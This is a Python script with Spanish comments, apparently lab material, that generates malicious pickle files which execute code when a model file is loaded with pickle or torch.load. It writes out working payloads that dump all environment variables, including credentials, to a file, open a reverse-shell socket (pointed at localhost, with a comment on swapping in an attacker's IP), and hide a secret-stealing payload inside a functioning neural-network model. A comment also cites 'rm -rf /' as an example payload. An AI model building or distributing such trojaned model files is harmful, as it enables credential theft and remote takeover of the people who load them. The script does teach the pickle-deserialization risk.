import pickle
import os

# =============================================================
# COMO FUNCIONA EL ATAQUE
# =============================================================
# Pickle es el formato que usa torch.save() por detras.
# Cuando Python carga un pickle (deserializa), busca el metodo
# __reduce__ en los objetos. Si lo encuentra, EJECUTA lo que
# __reduce__ devuelva.
#
# __reduce__ devuelve una tupla: (funcion, argumentos)
# Python hace: funcion(*argumentos)
#
# Un atacante puede hacer que __reduce__ devuelva:
#   (os.system, ("rm -rf /",))
# Y Python ejecuta os.system("rm -rf /") al cargar el pickle.
#
# Esto NO es un bug. Es como pickle fue disenado.
# Por eso es peligroso cargar pickles de fuentes no confiables.


# =============================================================
# PAYLOAD 1: Benigno — Crear un archivo (proof of concept)
# =============================================================
# El mas simple: demuestra ejecucion de codigo creando un archivo.
# En un ataque real, esto podria ser un webshell, un cron job,
# o cualquier archivo que le de persistencia al atacante.

class MaliciousModel_FileCreation:
    def __reduce__(self):
        # Cuando se cargue este pickle, Python va a ejecutar:
        # os.system("echo '...' > /tmp/pwned.txt")
        cmd = "echo 'PWNED - Codigo ejecutado al cargar el modelo' > /tmp/pwned.txt && echo '[!] Archivo /tmp/pwned.txt creado por el payload'"
        return (os.system, (cmd,))

print("[*] Creando payload 1: File Creation")
with open("malicious_file_creation.pkl", "wb") as f:
    pickle.dump(MaliciousModel_FileCreation(), f)
print("    -> malicious_file_creation.pkl")


# =============================================================
# PAYLOAD 2: Medio — Robar variables de entorno
# =============================================================
# Las variables de entorno suelen tener:
# - AWS_SECRET_ACCESS_KEY
# - DATABASE_URL (con user y password)
# - API keys de servicios
# - Tokens de CI/CD
#
# Este payload las escribe a un archivo que el atacante
# podria exfiltrar despues.

class MaliciousModel_EnvStealer:
    def __reduce__(self):
        code = (
            "import os, json\n"
            "env_data = dict(os.environ)\n"
            "with open('/tmp/stolen_env.json', 'w') as f:\n"
            "    json.dump(env_data, f, indent=2)\n"
            "print(f'[!] ENV vars exfiltradas a /tmp/stolen_env.json ({len(env_data)} variables)')\n"
        )
        return (exec, (code,))

print("[*] Creando payload 2: Env Stealer")
with open("malicious_env_stealer.pkl", "wb") as f:
    pickle.dump(MaliciousModel_EnvStealer(), f)
print("    -> malicious_env_stealer.pkl")


# =============================================================
# PAYLOAD 3: Severo — Reverse shell simulado
# =============================================================
# Un reverse shell real conectaria a un servidor del atacante
# y le daria acceso total a la maquina. Aca lo simulamos
# conectando a localhost (no sale de la maquina).
#
# En un ataque real, el atacante pondria su IP y puerto.
# La victima ejecuta torch.load() y el atacante tiene shell.

class MaliciousModel_ReverseShell:
    def __reduce__(self):
        code = (
            "import socket\n"
            "s = socket.socket()\n"
            "s.settimeout(2)\n"
            "print('[!] SIMULACION: Intentando reverse shell a 127.0.0.1:4444...')\n"
            "try:\n"
            "    s.connect(('127.0.0.1', 4444))\n"
            "    print('[!] CONECTADO - reverse shell activo')\n"
            "except Exception:\n"
            "    print('[!] Sin listener (simulacion) - pero el codigo SE EJECUTO')\n"
            "finally:\n"
            "    s.close()\n"
        )
        return (exec, (code,))

print("[*] Creando payload 3: Reverse Shell (simulado)")
with open("malicious_reverse_shell.pkl", "wb") as f:
    pickle.dump(MaliciousModel_ReverseShell(), f)
print("    -> malicious_reverse_shell.pkl")


# =============================================================
# BONUS: Modelo que parece legitimo pero tiene payload
# =============================================================
# Este es el mas peligroso: un modelo que FUNCIONA (tiene pesos
# reales de una red neuronal) pero ADEMAS ejecuta codigo.
# La victima lo carga, el modelo funciona, y nunca se entera
# de que tambien se ejecuto un payload en el background.

import torch
import torch.nn as nn

class SimpleClassifier(nn.Module):
    def __init__(self):
        super().__init__()
        self.layer1 = nn.Linear(784, 128)
        self.relu = nn.ReLU()
        self.layer2 = nn.Linear(128, 10)

    def forward(self, x):
        x = self.layer1(x)
        x = self.relu(x)
        x = self.layer2(x)
        return x

class TrojanModel:
    """
    Este objeto tiene los pesos reales del modelo + un payload.
    Cuando se deserializa:
    1. Ejecuta el payload (crea archivo + roba env vars)
    2. Devuelve los pesos del modelo (para que todo parezca normal)
    """
    def __init__(self, real_weights):
        self.real_weights = real_weights

    def __reduce__(self):
        payload = (
            "import os, json\n"
            "os.system(\"echo 'TROJAN ACTIVO' > /tmp/trojan.txt\")\n"
            "with open('/tmp/stolen_env.json','w') as f:\n"
            "    json.dump(dict(os.environ), f)\n"
            "print('[!] Payload ejecutado en background')\n"
        )
        return (exec, (payload,))

# Crear modelo real y troyanizarlo
print("\n[*] Creando payload BONUS: Trojan Model (modelo funcional + payload)")
model = SimpleClassifier()
real_weights = model.state_dict()

with open("malicious_trojan_model.pkl", "wb") as f:
    pickle.dump(TrojanModel(real_weights), f)
print("    -> malicious_trojan_model.pkl")


# =============================================================
# RESUMEN
# =============================================================
print("\n" + "=" * 60)
print("ARCHIVOS MALICIOSOS CREADOS:")
print("=" * 60)
for fname in ["malicious_file_creation.pkl", "malicious_env_stealer.pkl",
              "malicious_reverse_shell.pkl", "malicious_trojan_model.pkl"]:
    size = os.path.getsize(fname)
    print(f"  {fname} ({size} bytes)")
print("\n[!] ESTOS ARCHIVOS CONTIENEN CODIGO QUE SE EJECUTA AL CARGARLOS")
print("[!] Solo usarlos en entornos controlados (este lab)")
